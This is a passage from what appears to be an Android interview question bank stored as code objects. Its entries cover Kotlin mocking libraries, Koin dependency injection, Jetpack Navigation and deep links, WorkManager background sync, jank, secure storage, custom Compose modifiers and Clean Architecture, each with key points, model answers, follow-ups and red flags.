- **Mockito** is Java-first: Kotlin classes are final by default, which needed \`mockito-inline\` until Mockito 5 made the inline mock maker the default; \`mockito-kotlin\` adds \`whenever\`, \`argumentCaptor\` and suspend stubbing (\`onBlocking\`, \`verifyBlocking\`)
- Defaults differ: an unstubbed Mockito call returns a default value, an unstubbed strict MockK call throws — MockK surfaces missing setup, Mockito hides it
- Trade-offs: MockK has a heavier agent and slower first run; Mockito has wider Java tooling and is familiar to mixed teams
- Smell either way: reaching for \`mockkStatic\`/\`mockkObject\` to test code that should simply take the dependency as a constructor parameter
- Mock only boundaries you don't own or where the interaction is the behaviour; fake your own interfaces (tech-61)

\`\`\`kotlin
val repo = mockk<UserRepository>()
coEvery { repo.user("42") } returns User("42", "Ada")
val vm = ProfileViewModel(repo)
coVerify(exactly = 1) { repo.user("42") }
\`\`\``,
    answer: `- MockK is Kotlin-native: final classes, \`object\`s, extension functions and \`suspend\` stubbing (\`coEvery\`) out of the box
- Mockito (inline mock maker by default since v5, plus \`mockito-kotlin\`) is fine in mixed Java/Kotlin code
- The library matters less than restraint: mock boundaries, fake your own interfaces`,
    redFlags: `- Uses Mockito with Java-style mock setup in Kotlin
- Reaches for \`mockkStatic\`/\`mockkObject\` to test code that should simply take the dependency as a parameter`,
  },
  {
    id: 'tech-25',
    type: 'technical',
    num: 25,
    difficulty: 'M',
    star: true,
    section: 'Engineering',
    title: 'What is dependency injection and why use it?',
    tags: [ 'di', 'koin', 'testing' ],
    related: [ 'tech-26', 'tech-27' ],
    keyPoints: `- DI = providing dependencies to a class rather than having it create them
- Benefits: testability (swap real for fake), decoupling, single source of truth for object creation
- Forms: constructor injection (preferred — dependencies are explicit and the object is never half-built), field/setter injection (only when something else constructs the object), method injection (a dependency needed for one call)
- It is a pattern, not a library: passing collaborators into constructors by hand ("manual DI" from a composition root such as the \`Application\`) is already DI — frameworks only automate the wiring (Hilt vs Koin: tech-65, service locator risks: tech-51)`,
    answer: `- Default to constructor parameters for every collaborator a class uses
- Decide object creation in one place (the composition root) instead of inside the classes that use them
- Pick a framework only once hand-wiring gets painful — the pattern comes first`,
    followUp: `**Follow-up:** Constructor injection is preferred — so why do Activities and Fragments use field injection?
> The framework instantiates them through a no-arg constructor (and recreates them after rotation or process death), so you cannot pass arguments in. Hilt's \`@AndroidEntryPoint\` therefore injects \`@Inject lateinit var\` fields in \`onCreate\`/\`onAttach\`. Everything you construct yourself should still use constructor injection.`,
    redFlags: `- Thinks DI = using a framework (not the pattern itself)
- Uses field injection with \`lateinit var\` in classes they construct themselves`,
  },
  {
    id: 'tech-26',
    type: 'technical',
    num: 26,
    difficulty: 'M',
    star: false,
    section: 'Engineering',
    title: 'In Koin, what is the difference between `single`, `factory`, and `scoped`?',
    tags: [ 'di', 'koin' ],
    related: [ 'tech-25', 'tech-27' ],
    keyPoints: `- \`single { }\` / \`singleOf(::Impl)\`: created lazily on first request and cached for the lifetime of the Koin container (\`createdAtStart = true\` makes it eager)
- \`factory { }\` / \`factoryOf\`: a new instance on every \`get()\`/\`inject()\`
- \`scoped { }\` inside \`scope<CheckoutActivity> { }\` or \`scope(named("session")) { }\`: one instance per open scope; you create it (\`getKoin().createScope(id, qualifier)\`) and must \`close()\` it — Android helpers (\`activityScope()\`, \`fragmentScope()\`, \`ScopeActivity\`) close with the lifecycle
- \`viewModel { }\` / \`viewModelOf\` stores the instance in the \`ViewModelStore\`, so it survives rotation
- Interface binding: \`singleOf(::RoomUserRepository) { bind<UserRepository>() }\`
- Lifetime bugs: a \`single\` that receives a \`factory\` keeps that first instance forever (effectively a singleton); a \`single\` that receives a \`scoped\` object keeps it alive after the scope closes
- Catch missing definitions in CI with Koin's \`verify()\` / \`checkModules\` tests, since resolution otherwise fails only at runtime (tech-51)
- Hilt's equivalents are component scopes (tech-134)`,
    answer: `- \`single\`: one instance per Koin container; \`factory\`: a new instance per request; \`scoped\`: one per open scope that you must close
- Default to \`factory\`; promote to \`single\` for app-wide, expensive or shared objects; \`scoped\` for state shared within a bounded lifetime
- A longer-lived definition capturing a shorter-lived one freezes or leaks it — the classic Koin scoping bug`,
    followUp: `**Follow-up:** When would you use \`factory\` over \`single\`?
> When each caller needs its own isolated state — e.g., a ViewModel, a presenter that holds screen-specific state

**Follow-up:** What happens if you inject a \`factory\` dependency into a \`single\`?
> The \`single\` captures the first factory instance and holds it — effectively becomes a singleton. Classic scoping bug.`,
    redFlags: `- Makes everything \`single\` and then leaks per-screen state across screens
- Opens Koin scopes and never closes them`,
  },
  {
    id: 'tech-27',
    type: 'technical',
    num: 27,
    difficulty: 'M',
    star: false,
    section: 'Engineering',
    title: 'How do you structure Koin modules in a multi-module Android project?',
    tags: [ 'di', 'koin', 'modularization' ],
    related: [ 'sd-20', 'tech-25', 'tech-26' ],
    keyPoints: `- Each feature module exports its own \`Module\` via a top-level function (e.g., \`getFeedKoinModule()\`)
- App module collects and loads all modules: \`startKoin { modules(getFeatureAModule(), getFeatureBModule()) }\`
- Avoid cross-module direct dependencies — depend on interfaces defined in contract modules`,
    answer: `- Every feature module ships its own \`Module\`, returned by a function like \`getFeedKoinModule()\`
- The app module gathers them all in one \`startKoin { modules(...) }\` call
- Cross-module access goes through interfaces in contract modules, never direct implementation deps`,
    followUp: `**Follow-up:** How do you avoid circular module dependencies?
> Contract/interface modules that neither module owns. Feature A and B both depend on the contract, not each other.`,
    redFlags: `- Puts all DI in one giant module file`,
  },
  {
    id: 'tech-28',
    type: 'technical',
    num: 28,
    difficulty: 'M',
    star: false,
    section: 'Jetpack',
    title: 'What is Jetpack Navigation and what problem does it solve?',
    tags: [ 'navigation', 'architecture' ],
    related: [ 'sd-31', 'tech-29' ],
    keyPoints: `- Pieces: a \`NavHost\` (container), a \`NavController\` (owns the back stack of \`NavBackStackEntry\`s) and a graph of destinations with their arguments and deep links
- Views: XML graph + \`NavHostFragment\`; the Safe Args plugin generates \`Directions\`/\`Args\` classes
- Compose: since Navigation 2.8, routes can be \`@Serializable\` types — \`composable<Detail> { entry -> val args = entry.toRoute<Detail>() }\` — instead of string routes with manual argument parsing
- Each \`NavBackStackEntry\` is a \`LifecycleOwner\`, \`ViewModelStoreOwner\` and \`SavedStateRegistryOwner\`: \`hiltViewModel()\` scopes a ViewModel to the destination, and \`getBackStackEntry(graphRoute)\` scopes one to a nested graph (a checkout flow)
- Back stack control: \`popUpTo(route) { inclusive = true }\`, \`launchSingleTop\`, and \`saveState\`/\`restoreState\` for bottom-navigation multiple back stacks
- Results: write to \`previousBackStackEntry?.savedStateHandle\`; deep links per destination synthesize the parent stack (tech-29)
- Large apps: each feature exposes a \`NavGraphBuilder.featureGraph()\` extension and the app composes them (tech-102). Navigation 3, a newer Compose-first library, instead makes the back stack a list you own

\`\`\`kotlin
@Serializable data class Detail(val id: String)
NavHost(navController, startDestination = Home) {
    composable<Home> { HomeScreen(onOpen = { navController.navigate(Detail(it)) }) }
    composable<Detail> { DetailScreen(it.toRoute<Detail>().id) }
}
\`\`\``,
    answer: `- Navigation models screens as a graph owned by a \`NavController\`: back stack, arguments, deep links and transitions are declared, not hand-coded
- Pass ids through typed arguments (Safe Args, or \`@Serializable\` routes since Navigation 2.8), never whole objects
- Scope ViewModels to destinations or nested graphs, and let the graph own deep links and Up/back`,
    followUp: `**Follow-up:** How do you pass data between destinations safely?
> Typed arguments: Safe Args generated classes for XML graphs, or \`@Serializable\` route classes read with \`toRoute<T>()\` in Compose. Pass an id and reload the object from the repository; large objects in arguments bloat saved state and go stale.`,
    redFlags: `- Still manually doing \`supportFragmentManager.beginTransaction()\`
- Passes large objects as navigation arguments instead of an id to reload`,
  },
  {
    id: 'tech-29',
    type: 'technical',
    num: 29,
    difficulty: 'M',
    star: false,
    section: 'Jetpack',
    title: 'How do you handle deep links in Android?',
    tags: [ 'navigation', 'deep-links' ],
    related: [ 'sd-31', 'tech-28' ],
    keyPoints: `- Three kinds: custom-scheme links (\`myapp://item/42\`) that any app can also claim; plain web links (http/https) that show a chooser or open the browser; **Android App Links** — https links whose domain ownership is verified, so they open your app directly
- App Links need \`android:autoVerify="true"\` on the intent filter and \`https://<domain>/.well-known/assetlinks.json\` listing your package and signing-certificate SHA-256 (with Play App Signing, the Play signing key's fingerprint). Since Android 12, an unverified web link opens in the browser rather than your app
- Debug verification with \`adb shell pm get-app-links <pkg>\` and \`pm verify-app-links --re-verify <pkg>\`; fire a link with \`adb shell am start -a android.intent.action.VIEW -d "https://example.com/item/42"\`
- Navigation: declare the link on the destination (\`<deepLink>\` in XML, \`navDeepLink { uriPattern = "https://example.com/item/{id}" }\` in Compose); the library builds the synthetic back stack so Up works. The manifest still needs the intent filter (XML graphs can generate it via \`<nav-graph>\`)
- Entry points: a cold start arrives in \`onCreate\`; a running \`singleTop\`/\`singleTask\` host gets \`onNewIntent\` — call \`navController.handleDeepLink(intent)\` there
- Notifications and widgets use explicit deep links: \`NavDeepLinkBuilder\` creates the \`PendingIntent\`
- Treat every parameter as untrusted: validate ids, never load an arbitrary URL from a link into a WebView (tech-180), and when logged out stash the link and resume it after login`,
    answer: `- Declare links on destinations (nav graph / \`navDeepLink\`) plus a manifest intent filter, so the back stack is synthesized for you
- Verify https links as Android App Links (\`autoVerify\` + \`assetlinks.json\`) so they open the app without a chooser
- Handle both entry points (\`onCreate\` and \`onNewIntent\`) and treat every parameter as untrusted input`,
    followUp: `**Follow-up:** What's the difference between explicit and implicit deep links?
> Explicit: programmatic navigation via \`NavController\`. Implicit: triggered by external URL (web, push notification) via intent matching.`,
    redFlags: `- Parses the URL by hand in the Activity instead of declaring it on the destination
- Trusts deep-link parameters (ids, redirect URLs) without validation`,
  },
  {
    id: 'tech-30',
    type: 'technical',
    num: 30,
    difficulty: 'M',
    star: true,
    section: 'Jetpack',
    title: 'WorkManager vs Service vs JobScheduler — when do you use each?',
    tags: [ 'background', 'workmanager', 'palo-alto' ],
    related: [ 'sd-18', 'tech-31', 'tech-32' ],
    keyPoints: `- \`WorkManager\`: deferrable, guaranteed execution even after app restart or reboot. Best for: sync, upload, cleanup
- \`Service\` (Foreground): user-visible long-running work (music playback, location tracking)
- \`JobScheduler\`: system-level job scheduling (API 21+); WorkManager schedules through it on API 23+ and adds persistence, chaining, unique work and observability on top. Call it directly only for platform-only features such as Android 14's user-initiated data transfer jobs
- Coroutines/threads: for work that only needs to run while app is alive
- Periodic work (\`PeriodicWorkRequest\`) has a **15-minute minimum interval** and runs when constraints and the system allow, so timing is never exact; use \`AlarmManager\` when a precise time matters (exact alarms need a special permission — tech-200)
- Since Android 12 an app generally cannot start a foreground service from the background; short urgent work goes to an **expedited** WorkManager request (\`setExpedited\`), long work to a worker with \`setForeground\`, and Android 14+ requires a declared \`foregroundServiceType\` (tech-200)`,
    answer: `- Must finish even if the app dies → WorkManager
- User is watching it happen right now → foreground Service
- Only matters while the screen is alive → a coroutine in the right scope; call JobScheduler directly almost never`,
    followUp: `**Follow-up:** What guarantees does WorkManager provide that a plain coroutine doesn't?
> WorkManager persists work to a database — survives process death, reboots, and OOM kills. Coroutines die with the process.`,
    redFlags: `- Uses WorkManager for everything including real-time work
- Starts a background Service for periodic sync on Android 8+ and hits background-execution limits`,
  },
  {
    id: 'tech-31',
    type: 'technical',
    num: 31,
    difficulty: 'M',
    star: false,
    section: 'Jetpack',
    title: 'How do you chain work in WorkManager?',
    tags: [ 'background', 'workmanager', 'palo-alto' ],
    related: [ 'tech-30' ],
    keyPoints: `\`\`\`kotlin
WorkManager.getInstance(context)
    .beginWith(uploadWorker)
    .then(notifyWorker)
    .enqueue()
\`\`\`
- \`beginWith\` + \`then\` creates sequential chain
- \`beginWith(listOf(...))\` runs multiple workers in parallel then joins
- Output of one worker can be passed as input to the next via \`Data\`
- Only one-time work chains: \`PeriodicWorkRequest\` cannot be part of a chain, and its minimum interval is 15 minutes`,
    answer: `- Sequence steps with \`beginWith(worker).then(next)\`, then \`enqueue()\`
- \`beginWith(listOf(...))\` fans several workers out in parallel and joins them before the next step
- A worker returns output \`Data\`, which becomes the input of the worker after it`,
    redFlags: `- Has only used one-off \`enqueue\`, never chained`,
  },
  {
    id: 'tech-230',
    num: 230,
    difficulty: 'M',
    star: true,
    section: 'Jetpack',
    title: 'How do you sync local data to the server in the background with WorkManager?',
    tags: ['background', 'workmanager', 'sync', 'offline-first', 'room', 'truecaller'],
    related: ['tech-30', 'tech-31', 'tech-95', 'tech-82', 'sd-18', 'sd-158'],
    keyPoints: `**The pieces**
- **Request**: \`OneTimeWorkRequestBuilder<SyncWorker>()\` with constraints (\`NetworkType.CONNECTED\`) and \`setBackoffCriteria(EXPONENTIAL, 30s)\`
- **Unique name**: \`enqueueUniqueWork("sync", policy, request)\` so repeated saves never stack duplicate syncs
- **Worker**: \`CoroutineWorker.doWork()\` reads what to sync from Room, calls the API, returns a \`Result\`
- **Outbox**: the rows to sync carry a \`syncState\` (DIRTY / DELETED); the worker drains them, it is never handed the data

\`\`\`kotlin
// On every save (repository)
WorkManager.getInstance(ctx).enqueueUniqueWork(
  "note-sync", ExistingWorkPolicy.APPEND_OR_REPLACE,
  OneTimeWorkRequestBuilder<SyncWorker>()
    .setConstraints(Constraints(requiredNetworkType = NetworkType.CONNECTED))
    .setBackoffCriteria(BackoffPolicy.EXPONENTIAL, 30, TimeUnit.SECONDS)
    .build(),
)

@HiltWorker
class SyncWorker @AssistedInject constructor(
  @Assisted ctx: Context, @Assisted params: WorkerParameters,
  private val dao: NoteDao, private val api: NotesApi,
) : CoroutineWorker(ctx, params) {
  override suspend fun doWork(): Result {
    for (n in dao.pending()) {
      try {
        val res = api.put(n.id, n.toDto())            // idempotent: id made on the device
        dao.markClean(n.id, res.version, n.updatedAt) // guard: an edit made mid-upload stays DIRTY
      } catch (e: IOException) {
        return Result.retry()                         // backoff, then run again
      } catch (e: HttpException) {
        if (e.code() >= 500) return Result.retry()    // 4xx: log, skip this row
      }
    }
    return Result.success()
  }
}
\`\`\`

**How the scheduler and the worker meet**
1. \`enqueue\` stores the request in WorkManager's own database and returns at once, so it survives process death and reboot
2. WorkManager hands it to JobScheduler (API 23+), or runs it in-process at once when the app is alive and constraints hold
3. When the constraints are met, \`WorkerFactory\` (Hilt: \`HiltWorkerFactory\`) builds the worker and calls \`doWork()\` off the main thread
4. \`success()\` removes it; \`retry()\` reschedules with backoff; \`failure()\` stops it and cancels any chained work

**Policy choice**
- \`KEEP\`: ignore the new request if one is pending; an edit made during a running sync can wait for the next trigger
- \`APPEND_OR_REPLACE\`: queue a fresh pass after the running one, so that edit is synced too
- \`REPLACE\`: cancels a sync mid-upload; avoid for uploads

**Pull and periodic**
- A \`PeriodicWorkRequest\` (minimum 15 minutes) plus app start acts as a safety net for anything missed
- For changes made elsewhere, an FCM push enqueues the same unique work instead of polling`,
    answer: `- Save to Room as DIRTY, then \`enqueueUniqueWork\` a one-time \`SyncWorker\` with a network constraint and exponential backoff
- WorkManager persists the request and runs \`doWork()\` once there is network, surviving process death and reboot
- The worker reads pending rows, pushes them idempotently, marks them clean, and returns \`success()\` or \`retry()\``,
    followUp: `**Follow-up:** Why not pass the note to the worker as input \`Data\`?
> Input data is size-capped (about 10 KB) and becomes stale if the note is edited again before the worker runs. The database is the source of truth, so the worker reads the pending rows itself.

**Follow-up:** What happens if the user edits a note while the sync is uploading it?
> \`markClean\` is guarded by \`updatedAt\`, so the newer edit stays DIRTY, and \`APPEND_OR_REPLACE\` (or the next trigger) pushes it.`,
    redFlags: `- Syncing from \`viewModelScope\` or a plain coroutine, which dies with the process
- Passing the whole object to the worker instead of reading pending rows from the database
- Plain \`enqueue\` on every save, which stacks duplicate syncs
- Returning \`failure()\` on a network error instead of \`retry()\`
- Polling with \`PeriodicWorkRequest\` alone and expecting it to run faster than every 15 minutes`,
  },
  {
    id: 'tech-32',
    type: 'technical',
    num: 32,
    difficulty: 'E',
    star: false,
    section: 'Android Core',
    title: 'What are the different types of Android Services?',
    tags: [ 'services', 'background' ],
    related: [ 'tech-30', 'tech-33' ],
    keyPoints: `- **Started service**: runs until it stops itself or is stopped (\`startService\`)
- **Bound service**: clients bind to it, lifecycle tied to bound clients (\`bindService\`)
- **Foreground service**: shows a persistent notification, higher process priority (music, navigation)
- **IntentService** (deprecated): was a started service that handles work on a background thread — replaced by WorkManager + coroutines`,
    answer: `- Choose by who controls the lifetime: the service itself (started), its clients (bound), or the user-visible notification (foreground)
- Reach for a foreground service only for work the user knowingly keeps running
- New background jobs go to WorkManager, never a new \`IntentService\``,
    followUp: `**Follow-up:** When would you use a foreground service vs WorkManager?
> Foreground for ongoing user-visible work where the user expects it to keep running (music, navigation). WorkManager for fire-and-forget guaranteed work.`,
    redFlags: `- Runs long work in a plain started service and is surprised when Android 8+ kills it in the background
- Starts a foreground service without declaring its \`foregroundServiceType\` on Android 14+`,
  },
  {
    id: 'tech-33',
    type: 'technical',
    num: 33,
    difficulty: 'E',
    star: false,
    section: 'Android Core',
    title: 'What is a BroadcastReceiver?',
    tags: [ 'broadcast', 'android-components', 'palo-alto' ],
    related: [ 'tech-32', 'tech-70' ],
    keyPoints: `- \`BroadcastReceiver\`: responds to system-wide or app-level broadcast events (network change, boot completed, battery low)
- **Manifest registration**: receives broadcasts even when app is not running (limited by Android 8+ background restrictions)
- **Dynamic registration**: register in code (\`registerReceiver\`), only active while registered, must unregister to avoid leaks`,
    answer: `- Prefer runtime registration tied to a lifecycle; reserve manifest receivers for the few system broadcasts still allowed
- Pair every \`registerReceiver\` with an unregister in the mirror callback
- For "run something when X happens in the background", reach for WorkManager constraints instead`,
    followUp: `**Follow-up:** What did Android 8 change about broadcast receivers?
> Manifest-registered receivers for implicit broadcasts are mostly blocked. Apps must use dynamic registration or JobScheduler/WorkManager.

**Follow-up:** What are the two ways to register a BroadcastReceiver, and which one is tied to the component lifecycle?`,
    redFlags: `- Doesn't unregister dynamically registered receivers
- Registers a manifest receiver for \`CONNECTIVITY_ACTION\` on Android 8+ and wonders why it never fires`,
  },
  {
    id: 'tech-34',
    type: 'technical',
    num: 34,
    difficulty: 'M',
    star: false,
    section: 'Performance & Security',
    title: 'What is overdraw and how do you fix it?',
    tags: [ 'performance', 'rendering', 'ui' ],
    related: [ 'tech-35', 'tech-114' ],
    keyPoints: `- Overdraw = pixel drawn more than once per frame (background stacked under background)
- Detected with "Debug GPU Overdraw" in developer options (red = 4x overdraw)
- Fix by: removing unnecessary backgrounds, using \`clipRect\` in custom views, flattening view hierarchy`,
    answer: `- Overdraw means a pixel is painted repeatedly in one frame, usually stacked backgrounds
- "Debug GPU Overdraw" in developer options reveals it; red marks 4x repaint regions
- Fixes: drop redundant backgrounds, \`clipRect\` inside custom drawing, flatten the view tree`,
    followUp: `**Follow-up:** How does Compose help with overdraw vs View system?
> Compose's layout system naturally avoids overdraw because it composites correctly; also no XML backgrounds stacked unintentionally.`,
    redFlags: `- Leaves the theme's window background in place under a full-screen opaque layout background
- Guesses at overdraw instead of checking the Debug GPU Overdraw overlay`,
  },
  {
    id: 'tech-35',
    type: 'technical',
    num: 35,
    difficulty: 'M',
    star: true,
    section: 'Performance & Security',
    title: 'How do you detect and fix jank?',
    tags: [ 'performance', 'rendering', 'profiling', 'truecaller' ],
    related: [ 'tech-34', 'tech-9' ],
    keyPoints: `- Jank = frames that miss the display deadline and are shown late or dropped; the budget is 1000 / refresh rate — 16.7 ms at 60 Hz, 11.1 ms at 90 Hz, 8.3 ms at 120 Hz — shared between the main thread and RenderThread (pipeline: tech-54)
- **Lab tools**: Perfetto / system trace with your own \`Trace.beginSection\` labels, the Android Studio CPU profiler, "Profile HWUI rendering" bars, Layout Inspector recomposition counts for Compose; Macrobenchmark \`FrameTimingMetric\` (\`frameDurationCpuMs\`, \`frameOverrunMs\`) to catch regressions in CI
- **Field tools**: JankStats (per-frame jank with UI-state tags), the \`FrameMetrics\` API, and Play Vitals slow-rendering and frozen-frame (>700 ms, tech-162) rates
- **Common causes**: disk/network/SharedPreferences on main; heavy \`onBindViewHolder\` or inflation during scroll; nested layouts with repeated measure passes; allocation churn in \`onDraw\` triggering GC; large bitmap uploads; Compose recomposing too widely or doing work in composition
- **Fix order**: remove main-thread work first (cheapest, most common), then layout/measure cost, then draw/GPU cost (overdraw, layers, big textures); a Baseline Profile removes first-run JIT jank (tech-63)
- Measure on a low-end device with a release build — debug builds (especially Compose) are far slower and hide nothing useful`,
    answer: `- Jank is frames missing the refresh-rate budget (16.7 ms at 60 Hz, 8.3 ms at 120 Hz)
- Find the slow frames with traces in the lab (Perfetto, Macrobenchmark) and JankStats/Vitals in the field — measure before fixing
- Remove main-thread work first, then layout and draw/GPU cost, verified on a low-end release build`,
    followUp: `**Follow-up:** What tools do you use in production to catch jank?
> Firebase Performance, custom \`FrameMetricsAggregator\` reporting, Android Vitals (Play Console)`,
    redFlags: `- Tries fixes by intuition without capturing a trace
- Tests only on a flagship device and ships stutter to low-end phones`,
  },
  {
    id: 'tech-37',
    type: 'technical',
    num: 37,
    difficulty: 'M',
    star: false,
    section: 'Performance & Security',
    title: 'How do you securely store sensitive data on Android?',
    tags: [ 'security', 'storage', 'palo-alto', 'encryption', 'keystore' ],
    related: [ 'tech-164', 'tech-111' ],
    keyPoints: `- **Keystore**: store cryptographic keys, never extracted from hardware-backed storage
- **Jetpack Security (EncryptedSharedPreferences / EncryptedFile) is deprecated — no longer the primary recommendation**: use a Keystore-backed master key with app-level AES-GCM (or a maintained community replacement) to encrypt values at rest
- Never store tokens in plain SharedPreferences or files
- Don't hardcode secrets in source — use server-side token exchange`,
    answer: `- Keys belong in the Keystore — hardware-backed, so they never leave as plaintext
- \`EncryptedSharedPreferences\`/\`EncryptedFile\` (Jetpack Security) is deprecated — legacy, not the default
- Encrypt at rest with Keystore-backed AES-GCM; no plaintext tokens in prefs, no secrets in source`,
    followUp: `**Follow-up:** What's wrong with storing auth tokens in SharedPreferences?
> Unencrypted on rooted devices and copied by backups. Encrypt the token with a Keystore-backed AES-GCM key before storing it (Jetpack Security's \`EncryptedSharedPreferences\` is deprecated), and keep the token short-lived.`,
    redFlags: `- Stores tokens in plain SharedPreferences or hardcoded strings`,
  },
  {
    id: 'tech-40',
    type: 'technical',
    num: 40,
    difficulty: 'M',
    star: true,
    section: 'Kotlin',
    title: 'Inline functions and `reified`: when do you use them?',
    tags: [ 'kotlin', 'advanced', 'generics' ],
    related: [ 'tech-1', 'tech-4' ],
    keyPoints: `- Inline functions have their bytecode copied to call sites — no lambda allocation overhead
- \`reified\` type params let you use \`T::class\` at runtime inside inline functions — normally type params are erased by the JVM`,
    answer: `- \`inline\` copies the body into each call site — no lambda allocation overhead
- \`reified\` lets an inline function touch \`T::class\` at runtime despite JVM erasure`,
    followUp: `**Follow-up:** What's the performance cost of non-inline lambdas?
> Each lambda creates an anonymous class instance; inline avoids that allocation entirely.`,
    redFlags: `- Thinks \`reified\` works on non-inline functions`,
  },
  {
    id: 'tech-42',
    type: 'technical',
    num: 42,
    difficulty: 'M',
    star: false,
    section: 'Kotlin',
    title: 'What is the difference between `==` and `===` in Kotlin?',
    tags: [ 'kotlin', 'basics' ],
    related: [ 'tech-2', 'tech-1' ],
    keyPoints: `- \`==\` calls \`equals()\` (structural equality) and is null-safe: \`a == b\` compiles to \`a?.equals(b) ?: (b === null)\`
- \`===\` checks referential equality (same object in memory)
- For primitive-typed values \`===\` is deprecated (compiler warning) — it can't mean identity. With boxed values (\`Int?\`, generics) it is a trap: the JVM caches boxed integers -128..127, so \`===\` is true for small numbers and can be false for 1000
- Value classes forbid \`===\` entirely`,
    answer: `- \`==\` compares structure via \`equals()\` (null-safe); \`===\` requires the identical object
- Never use \`===\` on numbers: boxed values are cached only for -128..127, so identity results look random`,
    followUp: `**Follow-up:** When would \`==\` and \`===\` give different results?
> Two separate \`data class\` instances with the same fields: \`==\` is true, \`===\` is false.`,
    redFlags: `- Thinks \`==\` is reference equality (Java reflex)`,
  },
  {
    id: 'tech-44',
    type: 'technical',
    num: 44,
    difficulty: 'H',
    star: false,
    section: 'Jetpack',
    title: 'How do you create a custom `Modifier` in Compose?',
    tags: [ 'compose', 'advanced', 'ui' ],
    related: [ 'tech-120', 'tech-13', 'tech-108', 'tech-208' ],
    keyPoints: `- **Tier 1 — chain existing modifiers** in an extension: \`fun Modifier.cardSurface() = this.clip(RoundedCornerShape(12.dp)).background(...).padding(16.dp)\`. Covers most needs
- **Tier 2 — a \`@Composable\` modifier factory** when you need composition APIs (an animation, a \`CompositionLocal\`): it is evaluated at the call site and can't be skipped, so keep it small
- **Tier 3 — the \`Modifier.Node\` API** for new behaviour: a \`ModifierNodeElement\` (an immutable, \`equals\`-comparable description with \`create()\` and \`update(node)\`) plus a \`Modifier.Node\` that implements capability interfaces — \`DrawModifierNode\`, \`LayoutModifierNode\`, \`PointerInputModifierNode\`, \`SemanticsModifierNode\`, \`CompositionLocalConsumerModifierNode\`, \`ObserverModifierNode\`. Nodes are reused across recompositions (only \`update\` runs), have \`onAttach\`/\`onDetach\` and their own \`coroutineScope\`, and invalidate precisely (\`invalidateDraw()\`, \`invalidateMeasurement()\`)
- **Delegation**: a node can compose behaviour from other nodes by extending \`DelegatingNode\` and calling \`delegate(otherNode)\` — the delegated node is attached, detached and invalidated with its owner, so one modifier can combine, say, pointer input and drawing without stacking two modifier elements. Foundation's own clickable and focus modifiers are built this way
- **\`Modifier.composed {}\` is discouraged**: it runs a composition per use, allocates, and defeats skipping; Compose's own modifiers moved to \`Modifier.Node\` for performance
- Building blocks: \`drawBehind\` / \`drawWithContent\` / \`drawWithCache\` (cache \`Path\`s and brushes across frames), \`layout { measurable, constraints -> }\`, \`pointerInput(key) { detectTapGestures { } }\`, \`graphicsLayer { }\`
- Order matters: \`padding(8.dp).background(Red)\` and \`background(Red).padding(8.dp)\` paint different areas; lambda modifiers (\`offset { }\`, \`graphicsLayer { }\`) read state in layout/draw only, skipping recomposition

\`\`\`kotlin
fun Modifier.dot(color: Color) = this then DotElement(color)

private data class DotElement(val color: Color) : ModifierNodeElement<DotNode>() {
    override fun create() = DotNode(color)
    override fun update(node: DotNode) { node.color = color }
}

private class DotNode(var color: Color) : Modifier.Node(), DrawModifierNode {
    override fun ContentDrawScope.draw() {
        drawContent()
        drawCircle(color, radius = 4.dp.toPx(), center = Offset(size.width, 0f))
    }
}
\`\`\``,
    answer: `- Chain existing modifiers in an extension function first; use a small \`@Composable\` factory only when you need composition APIs
- For new behaviour implement \`Modifier.Node\`: a \`ModifierNodeElement\` (data + \`update\`) plus a node implementing \`DrawModifierNode\`, \`LayoutModifierNode\`, \`PointerInputModifierNode\`…
- Avoid \`Modifier.composed {}\` — it allocates per use and can't be skipped`,
    followUp: `**Follow-up:** What's the difference between \`Modifier.layout\` and \`Modifier.drawBehind\`?
> \`layout\` changes how the composable is measured and placed. \`drawBehind\` draws behind the content without affecting layout at all — and because it reads state only in the draw phase, an animated colour inside it never triggers recomposition.`,
    redFlags: `- Writes new modifiers with \`Modifier.composed {}\` and doesn't know the \`Modifier.Node\` API
- Ignores modifier order and is surprised that padding and background swap places
- Reads fast-changing state in composition (\`Modifier.offset(x.dp)\`) instead of the lambda form`,
  },
  {
    id: 'tech-45',
    type: 'technical',
    num: 45,
    difficulty: 'M',
    star: true,
    section: 'Architecture',
    title: 'What is Clean Architecture and how do you apply it to Android?',
    tags: [ 'architecture', 'clean-architecture', 'mvvm', 'palo-alto' ],
    related: [ 'tech-75', 'tech-102' ],
    keyPoints: `- Three layers on Android: **presentation** (UI + ViewModel state holders), **domain** (use cases and domain models — pure Kotlin, no Android, Retrofit or Room types), **data** (repository implementations, network and database sources)
- **Dependency rule**: source dependencies point inward — presentation → domain ← data. The domain declares the \`UserRepository\` interface; the data layer implements it (dependency inversion, tech-190)
- Google's architecture guide calls the domain layer **optional** — the data and UI layers are the required part; add use cases for logic that spans repositories or is shared by screens (\`GetCartTotalUseCase\` applying promo rules), not one per repository call (tech-132)
- **Models per layer**: DTO (serialization) → entity (Room) → domain model → UI model, mapped at boundaries; skip a mapping when two shapes would be identical
- **Errors**: translate \`HttpException\`/\`SQLiteException\` into domain errors (sealed \`DataError\`, \`Result\`) at the data boundary so the ViewModel never sees transport types
- **Enforcement**: layers can be packages; a \`:domain\` module built as a plain Kotlin/JVM module makes the rule compiler-enforced (it cannot import \`Context\`). In big apps split by feature first, with layers inside each feature (tech-102)
- **Payoff**: domain and ViewModels unit-test on the JVM with fakes; data sources can change (REST → GraphQL, cache policy) without touching UI. **Cost**: more classes, mappers and indirection — overkill for a small app

\`\`\`kotlin
class GetCartTotalUseCase(private val cart: CartRepository, private val promos: PromoRepository) {
    suspend operator fun invoke(): Money = cart.items().sumOf { it.price } - promos.activeDiscount()
}
\`\`\``,
    answer: `- Layers: presentation, optional domain (pure-Kotlin use cases), data; dependencies point inward and the domain owns the repository interfaces
- Apply it as a dependency direction, not a folder layout — business rules must compile without Android
- Add use cases only for real business logic (tech-132); start with packages and split into modules when enforcement is worth the build cost`,
    followUp: `**Follow-up:** Does Clean Architecture require a separate Gradle module per layer?
> No — layers can be packages. Separate modules make the dependency rule compiler-enforced (a \`:domain\` module with no Android plugin cannot import \`Context\`), at the cost of more build configuration.`,
    redFlags: `- Puts business logic in ViewModel or Repository
- Lets Android types (\`Context\`, \`Parcelable\`, Room annotations) leak into domain entities`,
  },
  {
    id: 'tech-46',
    type: 'technical',
    num: 46,
    difficulty: 'M',
    star: true,
    section: 'Architecture',
    title: 'How does MVI enforce unidirectional data flow?',
    tags: [ 'architecture', 'udf', 'mvi', 'state', 'compose', 'truecaller' ],
    related: [ 'tech-75', 'tech-45', 'tech-157' ],
    keyPoints: `- **UDF (Unidirectional Data Flow)**: state flows down, events flow up — one direction, no bidirectional binding loops
